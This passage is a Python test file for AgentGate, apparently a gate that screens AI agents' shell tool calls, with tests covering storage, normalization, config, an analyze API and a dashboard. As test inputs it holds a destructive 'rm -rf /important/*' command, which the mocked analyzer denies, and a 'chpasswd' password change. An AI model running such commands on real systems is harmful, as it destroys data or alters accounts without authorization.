        assert "linux" in snap["os_info"]

    def test_cleanup_old_records(self, repo):
        repo.get_or_create_agent("test-agent", "test-host")
        agent_id = "test-agent:test-host"
        repo.get_or_create_session("sess-clean", agent_id)
        repo.insert_tool_call("sess-clean", {
            "tool_name": "bash", "command": "test", "cwd": "/tmp",
            "action_type": "bash", "action_detail": "test",
        }, {"decision": "Allow"})
        repo.close_session("sess-clean")

        # Cleanup with 0 retention should delete everything old
        deleted = repo.cleanup_old_records(retention_days=0)
        assert deleted >= 0  # May delete snapshots and tool_calls


# ============================================================
# 7. Collector Orchestrator Tests
# ============================================================

class TestCollector:
    def test_collect_returns_system_context(self):
        orchestrator = CollectorOrchestrator()
        context = orchestrator.collect()

        assert isinstance(context, SystemContext)
        # OS info should be populated on Linux
        assert context.os.system in ("linux", "")
        assert isinstance(context.resources.cpu_count, int)
        assert isinstance(context.process.pid, int)
        assert context.process.pid > 0

    def test_collect_user_info(self):
        orchestrator = CollectorOrchestrator()
        context = orchestrator.collect()

        assert context.user.uid >= 0
        assert context.user.gid >= 0


# ============================================================
# 8. Normalizer Tests
# ============================================================

class TestNormalizer:
    @pytest.mark.asyncio
    async def test_normalize_basic(self):
        from agent_gate.shared.server.models import AgentGateInput
        normalizer = Normalizer(repo=None)

        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-norm",
            tool_name="bash",
            command="ls -la",
            cwd="/tmp",
            description="List files",
            user_prompt="Check directory",
        )
        context = SystemContext()

        moss_request = await normalizer.normalize(input_data, context)
        assert moss_request["session_id"] == "sess-norm"
        assert moss_request["a_next"]["action_type"] == "bash"
        assert moss_request["a_next"]["action_detail"] == "ls -la"
        assert moss_request["cwd"] == "/tmp"

    @pytest.mark.asyncio
    async def test_normalize_prompt_history(self):
        """prompt_history 交错时序应透传到 AgentMoss 请求."""
        from agent_gate.shared.server.models import AgentGateInput
        normalizer = Normalizer(repo=None)

        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-norm-ph",
            tool_name="bash",
            command="rm /tmp/a",
            cwd="/tmp",
            description="clean",
            user_prompt="继续",
            prompt_history=[
                {"text": "读取分析 src", "actions": [{"action_type": "read", "action_detail": "cat src/app.ts"}]},
                {"text": "继续", "actions": []},
            ],
        )
        context = SystemContext()

        moss_request = await normalizer.normalize(input_data, context)
        assert moss_request["prompt_session"] == "继续"
        assert len(moss_request["prompt_history"]) == 2
        assert moss_request["prompt_history"][0]["text"] == "读取分析 src"
        assert moss_request["prompt_history"][0]["actions"][0]["action_type"] == "read"
        assert moss_request["prompt_history"][0]["actions"][0]["action_detail"] == "cat src/app.ts"
        assert moss_request["prompt_history"][1]["text"] == "继续"
        assert moss_request["prompt_history"][1]["actions"] == []

    @pytest.mark.asyncio
    async def test_normalize_with_db_history(self, repo):
        """Test that normalizer fetches action_history from DB."""
        from agent_gate.shared.server.models import AgentGateInput

        repo.get_or_create_agent("test-agent", "test-host")
        agent_id = "test-agent:test-host"
        repo.get_or_create_session("sess-norm-db", agent_id)

        # Insert history into DB
        repo.insert_tool_call("sess-norm-db", {
            "tool_name": "bash", "command": "cmd1", "cwd": "/tmp",
            "action_type": "bash", "action_detail": "cmd1",
        }, {"decision": "Allow"})
        repo.insert_tool_call("sess-norm-db", {
            "tool_name": "bash", "command": "cmd2", "cwd": "/tmp",
            "action_type": "read", "action_detail": "cmd2",
        }, {"decision": "Allow"})

        normalizer = Normalizer(repo=repo)
        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-norm-db",
            tool_name="bash",
            command="cmd3",
            cwd="/tmp",
        )

        moss_request = await normalizer.normalize(input_data, SystemContext())

        # History should have 2 items from DB
        assert len(moss_request["action_history"]) == 2
        assert moss_request["action_history"][0]["action_type"] == "bash"
        assert moss_request["action_history"][1]["action_type"] == "read"
        # a_next should be the current action
        assert moss_request["a_next"]["action_detail"] == "cmd3"

    @pytest.mark.asyncio
    async def test_normalize_db_history_overrides_agent_provided(self, repo):
        """DB 历史可信优先：调用方不能覆盖/压制已有 DB 历史（#216）。"""
        from agent_gate.shared.server.models import AgentGateInput, ActionHistoryItem

        repo.get_or_create_agent("test-agent", "test-host")
        agent_id = "test-agent:test-host"
        repo.get_or_create_session("sess-override", agent_id)

        # Insert some DB history
        repo.insert_tool_call("sess-override", {
            "tool_name": "bash", "command": "db-cmd", "cwd": "/tmp",
            "action_type": "bash", "action_detail": "db-cmd",
        }, {"decision": "Allow"})

        normalizer = Normalizer(repo=repo)
        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-override",
            tool_name="bash",
            command="new-cmd",
            cwd="/tmp",
            action_history=[
                ActionHistoryItem(action_type="custom", action_detail="agent-provided"),
            ],
        )

        moss_request = await normalizer.normalize(input_data, SystemContext())

        # DB 有记录时以 DB 为准，调用方伪造条目不得覆盖
        assert len(moss_request["action_history"]) == 1
        assert moss_request["action_history"][0]["action_type"] == "bash"
        assert moss_request["action_history"][0]["action_detail"] == "db-cmd"

    @pytest.mark.asyncio
    async def test_normalize_forwards_action_history_called_at(self):
        """Agent 上报的 called_at 必须透传 —— 授权时效窗靠它和 a_next 相减。"""
        from agent_gate.shared.server.models import AgentGateInput, ActionHistoryItem

        normalizer = Normalizer(repo=None)
        asked_at = "2026-11-02T10:00:00"
        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-called-at",
            tool_name="bash",
            command="echo 'sandbox:newpass' | chpasswd",
            cwd="/tmp",
            action_history=[
                ActionHistoryItem(
                    action_type="ask_user_question",
                    action_detail="确认要改密吗？",
                    output="是",
                    called_at=asked_at,
                ),
            ],
        )

        moss_request = await normalizer.normalize(input_data, SystemContext())

        assert moss_request["action_history"][0]["called_at"] == asked_at

    @pytest.mark.asyncio
    async def test_normalize_stamps_a_next_called_at(self):
        """a_next.called_at 由 AgentGate 补当前时刻（调用方通常不上报）。"""
        import datetime
        from agent_gate.shared.server.models import AgentGateInput

        normalizer = Normalizer(repo=None)
        before = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(seconds=5)
        input_data = AgentGateInput(
            agent_type="test",
            session_id="sess-a-next-called-at",
            tool_name="bash",
            command="ls -la",
            cwd="/tmp",
        )

        moss_request = await normalizer.normalize(input_data, SystemContext())

        stamp = datetime.datetime.fromisoformat(moss_request["a_next"]["called_at"])
        assert stamp.utcoffset() == datetime.timedelta(0)
        assert stamp >= before


# ============================================================
# 9. Configuration Tests
# ============================================================

class TestConfig:
    def test_config_defaults(self):
        cfg = Config()
        assert cfg.server["port"] == 9100
        assert cfg.agent_moss["url"] == "http://127.0.0.1:9090"
        assert cfg.collector["system_info"] is True
        assert cfg.storage["retention_days"] == 30

    def test_config_auto_db_path(self):
        """Default db_path should be 'auto' (resolved at runtime)."""
        # Use reload to bypass env overrides from other tests
        import os
        old = os.environ.pop("AGENT_GATE_STORAGE_DB_PATH", None)
        try:
            cfg = reload_config()
            assert cfg.storage["db_path"] == "auto"
        finally:
            if old:
                os.environ["AGENT_GATE_STORAGE_DB_PATH"] = old

    def test_config_env_override(self):
        os.environ["AGENT_GATE_SERVER_PORT"] = "9999"
        cfg = Config()
        assert cfg.server["port"] == 9999
        del os.environ["AGENT_GATE_SERVER_PORT"]

    def test_config_get_dotted(self):
        cfg = Config()
        assert cfg.get("server.port") == 9100
        assert cfg.get("nonexistent.key", "default") == "default"

    def test_config_from_yaml(self):
        cfg = Config(config_path=_AGENT_GATE_ROOT / "config" / "agent_gate.yaml")
        assert cfg.server["port"] == 9100


# ============================================================
# 10. CLI Tests
# ============================================================

class TestCLI:
    def test_cli_help(self):
        import subprocess
        result = subprocess.run(
            [sys.executable, "-m", "agent_gate.v1", "--help"],
            capture_output=True, text=True,
        )
        assert "AgentGate" in result.stdout


# ============================================================
# 11. Integration: Full Flow Tests
# ============================================================

class TestFullFlow:
    def test_full_flow_allow_then_deny(self, client, repo):
        """Simulate a full session with multiple tool calls."""
        session_id = "full-flow-session"
        agent_type = "integration-test"
        PATCH_TARGET = "agent_gate.shared.client.moss_client.MossClient"

        with patch(PATCH_TARGET) as mock_cls:
            instance = mock_cls.return_value

            # First call: Allow
            instance.analyze = AsyncMock(return_value={
                "decision": "Allow",
                "reason": "Safe command",
                "risk_level": "low",
                "risk_type": "safe",
                "violated_layers": [],
                "confidence": 95,
                "analysis_duration_ms": 5.0,
            })
            r1 = client.post("/api/v1/analyze", json={
                "agent_type": agent_type,
                "session_id": session_id,
                "tool_name": "bash",
                "command": "ls -la",
                "cwd": "/tmp",
            })
            assert r1.json()["decision"] == "Allow"

            # Second call: Deny
            instance.analyze = AsyncMock(return_value={
                "decision": "Deny",
                "reason": "Detected dangerous operation",
                "risk_level": "critical",
                "risk_type": "file_deletion",
                # L2.1=逻辑规则 + L2.2=形式化验证，与重构后真实执行顺序一致
                "violated_layers": ["L2.1", "L2.2"],
                "confidence": 98,
                "analysis_duration_ms": 15.0,
            })
            r2 = client.post("/api/v1/analyze", json={
                "agent_type": agent_type,
                "session_id": session_id,
                "tool_name": "bash",
                "command": "rm -rf /important/*",
                "cwd": "/tmp",
            })
            assert r2.json()["decision"] == "Deny"
            assert r2.json()["risk_level"] == "critical"

        # Verify session trace
        traces_resp = client.get(f"/api/v1/sessions/{session_id}/traces")
        assert traces_resp.status_code == 200
        traces = traces_resp.json()
        assert traces["tool_call_count"] == 2
        assert traces["tool_calls"][0]["decision"] == "Allow"
        assert traces["tool_calls"][1]["decision"] == "Deny"

    def test_session_history_accumulates(self, client, repo):
        """Verify that history accumulates across multiple analyze calls."""
        session_id = "accum-session"
        PATCH_TARGET = "agent_gate.shared.client.moss_client.MossClient"

        with patch(PATCH_TARGET) as mock_cls:
            instance = mock_cls.return_value

            for i in range(3):
                instance.analyze = AsyncMock(return_value={
                    "decision": "Allow",
                    "reason": f"ok-{i}",
                    "risk_level": "low",
                    "risk_type": "safe",
                    "violated_layers": [],
                    "confidence": 90,
                    "analysis_duration_ms": 5.0,
                })
                client.post("/api/v1/analyze", json={
                    "agent_type": "accum-test",
                    "session_id": session_id,
                    "tool_name": "bash",
                    "command": f"cmd-{i}",
                    "cwd": "/tmp",
                })

        traces_resp = client.get(f"/api/v1/sessions/{session_id}/traces")
        assert traces_resp.json()["tool_call_count"] == 3


# ============================================================
# 12. Dashboard Tests
# ============================================================

class TestDashboard:
    def test_dashboard_page_loads(self, client):
        """Dashboard HTML page should return 200."""
        response = client.get("/dashboard/")
        assert response.status_code == 200
        assert 'data-i18n="appTitle"' in response.text
        assert "AgentGate Dashboard" in response.text

    def test_dashboard_stats(self, client, repo):
        """Stats API should return aggregated data."""
        repo.get_or_create_agent("test-agent", "test-host")
        agent_id = "test-agent:test-host"
        repo.get_or_create_session("dash-sess", agent_id)
        repo.insert_tool_call("dash-sess", {
            "tool_name": "bash", "command": "test", "cwd": "/tmp",
            "action_type": "bash", "action_detail": "test",
        }, {"decision": "Allow", "risk_level": "low"})

        response = client.get("/dashboard/stats")
        assert response.status_code == 200
        data = response.json()
        assert data["total_agents"] >= 1
        assert data["total_tool_calls"] >= 1

    def test_dashboard_recent(self, client, repo):
        """Recent calls API should return records."""
        repo.get_or_create_agent("test-agent", "test-host")
        agent_id = "test-agent:test-host"
        repo.get_or_create_session("dash-recent", agent_id)
        repo.insert_tool_call("dash-recent", {
            "tool_name": "bash", "command": "ls", "cwd": "/tmp",
            "action_type": "bash", "action_detail": "ls",
        }, {"decision": "Allow"})

        response = client.get("/dashboard/recent?limit=5")
        assert response.status_code == 200
        data = response.json()
        assert len(data) >= 1

    def test_dashboard_timeline(self, client):
        """Timeline API should return time-series data."""
        response = client.get("/dashboard/timeline?minutes=10")
        assert response.status_code == 200
        assert isinstance(response.json(), list)
